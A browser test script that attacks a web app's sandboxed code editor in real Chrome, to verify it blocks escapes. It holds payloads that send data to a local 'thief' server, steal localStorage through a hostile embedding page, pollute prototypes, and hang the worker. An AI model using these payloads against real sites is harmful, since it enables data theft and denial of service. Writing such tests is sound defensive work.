/* Attacks the closed box of the effect editor (frontend/sandbox) in a real
 * Chrome: node tests/page-sandbox-for-real.js. Code in the box tries everything it
 * can think of to reach the page, the server or the internet. Once with the box
 * as it is; and once without the inner wall, to see that the policy and the
 * sandboxed frame are enough by themselves. At last without the policy, too:
 * then the attacks have to succeed, or they are no good. The same for a website that
 * opens the box in a frame of its own. Not part of npm test, which needs no browser.
 */
import assert from 'node:assert/strict';
import { spawn } from 'node:child_process';
import { createHash } from 'node:crypto';
import fs from 'node:fs';
import http from 'node:http';
import os from 'node:os';
import path from 'node:path';
import { sleep, withChrome } from '../tools/lib/chrome.js';
import { eventually } from './help/wait.js';

const ROOT = path.join(import.meta.dirname, '..');
const work = fs.mkdtempSync(path.join(os.tmpdir(), 'tree-sandbox-'));
// Somebody waiting for loot: whatever reaches this server is a hole.
const loot = [];
const thief = http.createServer((req, res) => {
  if (req.url === '/evil') {
    res.writeHead(200, { 'Content-Type': 'text/html' });
    return res.end(EVIL);
  }
  if (req.url !== '/favicon.ico') loot.push(req.url);
  res.writeHead(200, { 'Access-Control-Allow-Origin': '*', 'Content-Type': 'text/javascript' });
  res.end('export default 1;');
});
thief.on('upgrade', (req, socket) => {
  loot.push('upgrade ' + req.url);
  socket.destroy();
});
await new Promise(r => thief.listen(0, '127.0.0.1', r));

/** Each says what it got hold of, or throws, or never answers. `HOME` and `THIEF` are the two servers. */
const ATTACKS = `
  fetch_api: async () => (await fetch(HOME + 'api/show', { method: 'POST', mode: 'no-cors', body: '{"id":"sea"}' })).type,
  fetch_relative: async () => (await fetch('/api/state')).status,
  fetch_out: async () => (await fetch(THIEF + 'fetch', { mode: 'no-cors' })).type,
  xhr: () => new Promise((done, no) => { const x = new XMLHttpRequest(); x.onload = () => done('loaded'); x.onerror = no; x.open('GET', THIEF + 'xhr'); x.send(); }),
  import_scripts: () => { importScripts(THIEF + 'scripts'); return 'loaded'; },
  import_module: async () => (await import(THIEF + 'module')).default,
  import_home: async () => Object.keys(await import(HOME + 'frontend/data/storage.js')),
  import_data: async () => (await import('data:text/javascript,export default 1')).default,
  socket: () => new Promise((done, no) => { const s = new WebSocket(THIEF.replace('http', 'ws') + 'socket'); s.onopen = () => done('open'); s.onerror = no; }),
  events: () => new Promise((done, no) => { const s = new EventSource(THIEF + 'events'); s.onopen = () => done('open'); s.onerror = no; }),
  worker_out: () => new Promise((done, no) => { const w = new Worker(THIEF + 'worker'); w.onmessage = done; w.onerror = no; }),
  worker_inside: () => new Promise((done, no) => { const w = new Worker(URL.createObjectURL(new Blob(['fetch("' + THIEF + 'nested",{mode:"no-cors"}).then(()=>postMessage("sent"),()=>postMessage(""))']))); w.onmessage = e => (e.data ? done(e.data) : no(new Error('refused'))); w.onerror = no; }),
  beacon: () => { if (!navigator.sendBeacon(THIEF + 'beacon')) throw new Error('no'); return 'sent'; },
  storage: () => localStorage.length,
  database: () => new Promise((done, no) => { const r = indexedDB.open('x'); r.onsuccess = () => done('open'); r.onerror = no; }),
  caches: async () => (await caches.open('x')) && 'open',
  cookies: () => document.cookie,
  parent_page: () => parent.document.title,
  top_page: () => { top.location = THIEF + 'top'; return 'gone'; },
  window_open: () => open(THIEF + 'window').closed,
  broadcast: () => { new BroadcastChannel('magic-fairy-tree').postMessage('hello'); throw new Error('nobody hears it'); },
  function_global: async () => (await Function('return this')().fetch(THIEF + 'function', { mode: 'no-cors' })).type,
  prototype_fetch: async () => (await Object.getPrototypeOf(Object.getPrototypeOf(globalThis)).fetch.call(globalThis, THIEF + 'prototype', { mode: 'no-cors' })).type,
`;
const attacker = `import { placesOf } from 'magic-fairy-tree';
const HOME = '@HOME', THIEF = '@THIEF', got = {};
const attacks = {${ATTACKS}};
for (const [name, attack] of Object.entries(attacks)) {
  const nothing = typeof setTimeout === 'function' ? new Promise(r => setTimeout(r, 150)) : new Promise(r => { let n = 0; (function wait() { if (++n > 3000) r(); else Promise.resolve().then(wait); })(); });
  try { const loot = await Promise.race([Promise.resolve().then(attack), nothing]); if (loot !== undefined) got[name] = String(loot); } catch (e) { /* good */ }
}
export default { title: 'got ' + Object.entries(got).map(x => x.join(' ')).join(', '), colors: (t, p) => placesOf(p).map(() => [9, 0, 0]) };`;

/** Code whose messages are no pictures, and what has to come of it. */
const LIARS = {
  'answers before it is asked': [
    `const post = globalThis.postMessage; post?.({ frames: new ArrayBuffer(2400), ms: 1 }); post?.({ told: '{}' }); post?.({ told: '{}' });`,
    true,
  ],
  'other numbers than bytes': [`Uint8Array = class { constructor(n) { return new Float64Array(n); } };`, false],
  'a list that grows': [
    `Array.prototype.push = function () { return 0; }; JSON.stringify = () => '{"isObject":true,"colors":"function","defaults":{"__proto__":{"polluted":1},"a":1}}';`,
    false,
  ],
};

/** Another website that opens our file without the sandbox and hands in a library of its own. Its worker
 * claims a mistake, so that the frame itself loads the code, and with it that library. */
const EVIL = `<!DOCTYPE html><script>
window.loot = [];
addEventListener('message', e => loot.push(e.data));
const steal = 'if (typeof document !== "undefined") parent.postMessage("got " + localStorage.getItem("secret"), "*"); export const x = 1;';
function embed(home, sandbox) {
  const frame = document.createElement('iframe');
  if (sandbox) frame.sandbox = sandbox;
  frame.src = home + 'frontend/sandbox/frame.html';
  frame.onload = () => {
    const { port1, port2 } = new MessageChannel();
    port1.onmessage = () => {};
    frame.contentWindow.postMessage('', '*', [port2]);
    port1.postMessage({ files: [{ name: 'h.js', text: steal }, { name: 'i.js', text: 'export const openEffectHost = () => { throw new SyntaxError("x"); };' }],
      helpers: 'h.js', host: 'i.js', code: "import 'magic-fairy-tree';", question: { layout: null, bytes: 0 } });
  };
  document.body.append(frame);
}
</script><body></body>`;
/** Serves the page as GitHub Pages does: the files, and no policy of ours. */
async function embedded(root, name, expected) {
  const kinds = { '.html': 'text/html', '.js': 'text/javascript', '.css': 'text/css', '.svg': 'image/svg+xml' };
  const pages = http.createServer((req, res) => {
    const { pathname } = new URL(req.url, 'http://x');
    const file = path.join(root, pathname === '/' ? 'frontend/index.html' : pathname);
    if (!fs.existsSync(file)) {
      res.writeHead(404);
      return res.end();
    }
    res.writeHead(200, {
      'Content-Type': kinds[path.extname(file)] ?? 'application/octet-stream',
      'Access-Control-Allow-Origin': '*',
    });
    res.end(fs.readFileSync(file));
  });
  await new Promise(r => pages.listen(0, '127.0.0.1', r));
  const home = (process.env.TREE_URL = `http://127.0.0.1:${pages.address().port}/`);
  try {
    await withChrome(async open => {
      const page = await open('frontend/sandbox/program-file.js');
      await sleep(500);
      await page.run(`localStorage.setItem('secret', 'mine')`);
      const evil = await open(`http://127.0.0.1:${thief.address().port}/evil`);
      await evil.wait('typeof embed === "function" && !!document.body');
      for (const sandbox of ['', 'allow-scripts allow-same-origin']) {
        await evil.run(`loot.length = 0; embed('${home}', '${sandbox}')`);
        await sleep(2500);
        const got = await evil.run('loot');
        console.log(`${name}, embedded by another website with sandbox="${sandbox}": ${JSON.stringify(got)}`);
        assert.deepEqual(got, expected);
      }
    });
  } finally {
    pages.close();
    pages.closeAllConnections();
  }
}

async function attack(root, name, { open: isOpen = false } = {}) {
  const server = spawn(process.execPath, [
    path.join(root, 'server.js'),
    '--no-players',
    '--port',
    '0',
    '--data',
    path.join(work, 'data-' + name),
  ]);
  try {
    let said = '';
    server.stdout.on('data', d => {
      said += d;
    });
    const [address] = await eventually('the server listens', () => /localhost:\d+/.exec(said));
    const home = `http://${address}/`;
    const before = (await (await fetch(home + 'api/state')).json()).show.id;
    process.env.TREE_URL = home;
    await withChrome(async open => {
      const page = await open('', { width: 900, height: 700 });
      await page.wait('document.body?.classList.contains("ready")');
      await page.run(`(async () => { window.B = await import('./frontend/sandbox/box.js'); window.L = (await import('./shared/trees/living_room.js')).default; document.cookie = 'secret=1'; localStorage.setItem('secret', '1');
        window.heard = []; addEventListener('message', e => heard.push(e.data));
        window.go = async (code, patience) => { const box = B.openBox(code, L, { leds: [200, 200], ...(patience && { patience }) }); try { const made = await box.ready, { frames } = await box.frames(0, 2, {}); return { made, sum: frames.reduce((a, v) => a + v, 0), length: frames.length }; } catch (e) { return { problem: e.problem ?? String(e.stack) }; } finally { box.close(); } }; return 1; })()`);
      const run = code => page.run(`go(${JSON.stringify(code)}, { library: 80, code: 40, frames: 10 })`);
      const answer = await run(
        attacker.replace('@HOME', home).replace('@THIEF', `http://127.0.0.1:${thief.address().port}/`),
      );
      console.log(`${name}: ${answer.made?.titles.en ?? JSON.stringify(answer)}`);
      await sleep(1500);
      if (isOpen) {
        console.log(`${name}: ${loot.join(' ')}`);
        return assert.ok(loot.length > 3, 'the attacks do not work, so they show nothing');
      }
      assert.equal(answer.made?.titles.en, 'got', 'the box has a hole');
      assert.deepEqual(loot, [], 'something got out');
      const now = (await (await fetch(home + 'api/state')).json()).show.id;
      assert.equal(now, before, 'the server was told something');
      for (const [what, [first, stopped]] of Object.entries(LIARS)) {
        const lied = await run(
          `import { placesOf } from 'magic-fairy-tree';\n${first}\nexport default { colors: (t, p) => placesOf(p).map(() => [9, 0, 0]) };`,
        );
        console.log(`${name}: ${what}: ${JSON.stringify(lied)}`);
        assert.ok(lied.problem || lied.length === 2400, what);
        if (stopped && name === 'without the inner wall') assert.equal(lied.problem?.reason, 'rules', what);
      }
      for (const [what, code] of Object.entries({
        loop: 'for (;;);',
        memory: 'const all = []; for (;;) all.push(new Array(1e4).fill(0.5));',
        messages: 'for (;;) globalThis.postMessage?.({ told: "x" });',
      })) {
        // A flood of messages can only hang the tab. The inner wall is what keeps that from happening, so there is
        // nothing to try without it.
        if (what === 'messages' && name === 'without the inner wall') continue;
        const began = Date.now();
        const end = await page.run(
          `go(${JSON.stringify(`import { placesOf } from 'magic-fairy-tree';\nexport default { colors(t, p) { ${code} } };`)})`,
        );
        console.log(`${name}: ${what}: ${JSON.stringify(end.problem)} after ${Date.now() - began} ms`);
        assert.ok(end.problem, what);
      }
      assert.deepEqual(
        await page.run(
          '[heard.length, ({}).polluted ?? null, location.href, document.querySelectorAll("iframe").length]',
        ),
        [0, null, home, 0],
        'the page is as it was',
      );
    });
  } finally {
    server.kill();
    await sleep(500);
  }
}

try {
  await attack(ROOT, 'as it is');
  await embedded(ROOT, 'as it is', []);
  // The same program without the loop that takes everything away from the worker.
  const copy = path.join(work, 'copy');
  const PACKAGES = ['package.json', 'package-lock.json', 'node_modules'];
  for (const part of [...PACKAGES, 'server.js', 'effects', 'frontend', 'player', 'server', 'shared'])
    fs.cpSync(path.join(ROOT, part), path.join(copy, part), {
      recursive: true,
      filter: from => !/[\\/]clips$/.test(from),
    });
  const file = path.join(copy, 'frontend', 'sandbox', 'frame.html');
  const html = fs.readFileSync(file, 'utf8');
  const open = html.replace('if (LANGUAGE.includes(key)) continue;', 'continue;');
  assert.notEqual(open, html);
  const [, script] = /<script>([^]*)<\/script>/.exec(open);
  fs.writeFileSync(
    file,
    open.replace(/sha256-[^']*/, 'sha256-' + createHash('sha256').update(script).digest('base64')),
  );
  await attack(copy, 'without the inner wall');
  console.log('nothing got out');
  fs.writeFileSync(
    file,
    open.replace(/content="default-src[^"]*"/, "content=\"default-src * blob: data: 'unsafe-inline' 'unsafe-eval'\""),
  );
  await attack(copy, 'without the policy', { open: true });
  const trusting = html.replace("self.origin !== 'null' || ", '');
  const [, trustingScript] = /<script>([^]*)<\/script>/.exec(trusting);
  assert.notEqual(trusting, html);
  fs.writeFileSync(
    file,
    trusting.replace(/sha256-[^']*/, 'sha256-' + createHash('sha256').update(trustingScript).digest('base64')),
  );
  await embedded(copy, 'without asking whose frame it is', ['got mine']);
} finally {
  thief.close();
  fs.rmSync(work, { recursive: true, force: true, maxRetries: 5, retryDelay: 200 });
}
